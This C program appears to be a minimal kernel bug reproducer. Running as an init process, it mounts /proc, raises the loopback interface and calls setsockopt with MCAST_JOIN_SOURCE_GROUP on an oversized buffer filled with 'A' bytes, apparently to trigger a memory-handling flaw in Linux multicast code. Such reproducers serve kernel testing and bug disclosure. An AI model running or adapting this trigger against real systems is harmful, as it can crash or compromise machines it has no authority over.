#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/mount.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <net/if.h>
#include <netinet/in.h>
int main(void){
 mkdir("/proc",0755); mount("proc","/proc","proc",0,NULL);
 int s=socket(AF_INET,SOCK_DGRAM,0);
 struct ifreq ifr; memset(&ifr,0,sizeof ifr); strcpy(ifr.ifr_name,"lo");
 ifr.ifr_flags=IFF_UP|IFF_RUNNING; printf("[mc] setflags=%d\n",ioctl(s,SIOCSIFFLAGS,&ifr));
 unsigned char buf[0x108]; memset(buf,0x41,sizeof buf);
 /* group_source_req: gsr_group(16) gsr_source(16) gsr_interface(4) */
 *(unsigned short*)(buf+0)=AF_INET; *(unsigned short*)(buf+0x10)=AF_INET;
 /* group addr 224.0.0.1 at buf+8 ; source 127.0.0.1 at buf+0x18 */
 buf[8]=224;buf[9]=0;buf[10]=0;buf[11]=1;
 buf[0x18]=127;buf[0x19]=0;buf[0x1a]=0;buf[0x1b]=1;
 *(int*)(buf+0x20)=ifr.ifr_ifindex;
 errno=0;
 int r=setsockopt(s,IPPROTO_IP,MCAST_JOIN_SOURCE_GROUP,buf,0x108);
 printf("[mc] setsockopt=%d errno=%d\n",r,errno);
 printf("[mc] DONE\n"); sync(); while(1)sleep(3600);
}
